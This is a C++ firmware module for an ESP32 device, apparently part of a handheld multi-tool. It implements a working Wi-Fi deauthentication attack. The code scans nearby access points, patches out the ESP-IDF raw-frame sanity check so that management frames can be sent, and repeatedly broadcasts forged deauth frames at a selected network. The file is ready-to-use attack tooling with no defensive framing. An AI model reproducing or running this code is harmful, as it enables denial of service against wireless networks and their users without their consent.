#include "wifi_deauth.h"

extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2, int32_t arg3) {
	if (arg == 31337) return 1;
	else return 0;
}

namespace wifi_deauth_mod {

wifi_init_config_t cfg = WIFI_INIT_CONFIG_DEFAULT();
wifi_config_t ap_config;

const uint8_t BROADCAST[6] = {0xff, 0xff, 0xff, 0xff, 0xff, 0xff};

uint8_t deauthFrame[26] = {
	0xc0, 0x00, 0x3a, 0x01,                // Frame control (Deauth), duration
	0xff, 0xff, 0xff, 0xff, 0xff, 0xff,    // Dest Mac
	0x00, 0x00, 0x00, 0x00, 0x00, 0x00,    // Src Mac
	0x00, 0x00, 0x00, 0x00, 0x00, 0x00,    // BSSID
	0xf0, 0xff,                            // seq/frag number
	0x02, 0x00                             // Reason code 2 = previous auth no longer valid
};

struct Ap {
	uint8_t bssid[6];
	uint8_t channel;
	char ssid[33];
	wifi_auth_mode_t auth;
};

Ap aps[24];
int apCount			 = 0;
int apIndex			 = 0;
bool startAttack = false;

const char* auth_name(wifi_auth_mode_t m) {
  switch (m) {
    case WIFI_AUTH_OPEN:            return "OPEN";
    case WIFI_AUTH_WEP:             return "WEP";
    case WIFI_AUTH_WPA_PSK:         return "WPA";
    case WIFI_AUTH_WPA2_PSK:        return "WPA2";
    case WIFI_AUTH_WPA_WPA2_PSK:    return "WPA/WPA2";
    case WIFI_AUTH_WPA2_ENTERPRISE: return "WPA2-ENT";
    case WIFI_AUTH_WPA3_PSK:        return "WPA3";
    case WIFI_AUTH_WPA2_WPA3_PSK:   return "WPA2/WPA3";
    default:                        return "OTHER";
  }
}

void changeChannel(int ch) {
	esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
	delay(1);
}

void startWiFiAttack(uint8_t ch) {
	ap_config.ap.ssid_hidden =     1;
	ap_config.ap.beacon_interval = 10000;
	ap_config.ap.ssid_len =        0;
	esp_wifi_init(&cfg);
	esp_wifi_set_storage(WIFI_STORAGE_RAM);
	esp_wifi_set_mode(WIFI_MODE_AP);
	esp_wifi_set_config(WIFI_IF_AP, &ap_config);
	esp_wifi_start();
	changeChannel(ch);
	esp_wifi_set_promiscuous(true);
	esp_wifi_set_max_tx_power(82);
}

void sendDeauthFrame(const uint8_t *bssid, const uint8_t *sta, uint8_t ch) {
	changeChannel(ch);
	memcpy(&deauthFrame[4],  sta,   6);
	memcpy(&deauthFrame[10], bssid, 6);
	memcpy(&deauthFrame[16], bssid, 6);
	for (int i=0; i<3; i++)
		esp_wifi_80211_tx(WIFI_IF_AP, deauthFrame, 26, false);
	memcpy(&deauthFrame[4],  bssid, 6);
	memcpy(&deauthFrame[10], sta,   6);
	memcpy(&deauthFrame[16], sta,   6);
	for (int i=0; i<3; i++)
		esp_wifi_80211_tx(WIFI_IF_AP, deauthFrame, 26, false);
}

void begin(Adafruit_SSD1306 &display){
	apCount = 0;
	apIndex = 0;
	startAttack = false;
	display.clearDisplay();
	display.setTextSize(1);
	display.setTextColor(SSD1306_WHITE);
	display.setCursor(0, 0);
	display.println("WifiDeauth");
	display.println("Scanning network...");
	display.display();
	WiFi.mode(WIFI_STA);
	WiFi.disconnect();
	delay(100);
	int n = WiFi.scanNetworks(false, true);
	for (int i=0; i<n && apCount<24; i++){
		memcpy(aps[apCount].bssid, WiFi.BSSID(i), 6);
		aps[apCount].channel = WiFi.channel(i);
		strlcpy(aps[apCount].ssid, WiFi.SSID(i).c_str(), sizeof(aps[apCount].ssid));
		aps[apCount].auth = WiFi.encryptionType(i);
		apCount++;
	}
	WiFi.scanDelete();
	if (apCount) startWiFiAttack(aps[0].channel);
}
void tick(Adafruit_SSD1306 &display, int delta, bool enter){
	display.clearDisplay();
	display.setCursor(0, 0);
	if (!apCount) {
		display.printf("AP count : 0");
		display.display();
		return;
	}
	if (delta != 0)
		apIndex = ((apIndex + delta) % apCount + apCount) % apCount;
	if (enter)
		startAttack = !startAttack;
	display.printf(
			"%d/%d\n\n%s\nCH: %02d | %s\n\n%s\n",
			apIndex + 1, apCount,
			aps[apIndex].ssid[0] ? aps[apIndex].ssid : "<hidden>",
			aps[apIndex].channel,
			auth_name(aps[apIndex].auth),
			startAttack ? "Attacking" : "...");
	display.display();
	if (startAttack) {
		for (int r=0; r<55; r++) 
			sendDeauthFrame(aps[apIndex].bssid, BROADCAST, aps[apIndex].channel);
	}
	// for (int a=0; a<apCount; a++) {
		// for (int r=0; r<55; r++)
		// 	sendDeauthFrame(aps[a].bssid, BROADCAST, aps[a].channel);
		// display.printf("AP: %s CH: %d\n", aps[a].bssid, aps[a].channel);
		// display.display();
	// }
}

void end(){
  esp_wifi_set_promiscuous(false);
	WiFi.scanDelete();
  WiFi.disconnect(true);
  WiFi.mode(WIFI_OFF);
}

const Module wifi_deauth = {
	"WifiDeauth",
	&::wifi_deauth,
	wifi_deauth_mod::begin,
	wifi_deauth_mod::tick,
	wifi_deauth_mod::end
};
}
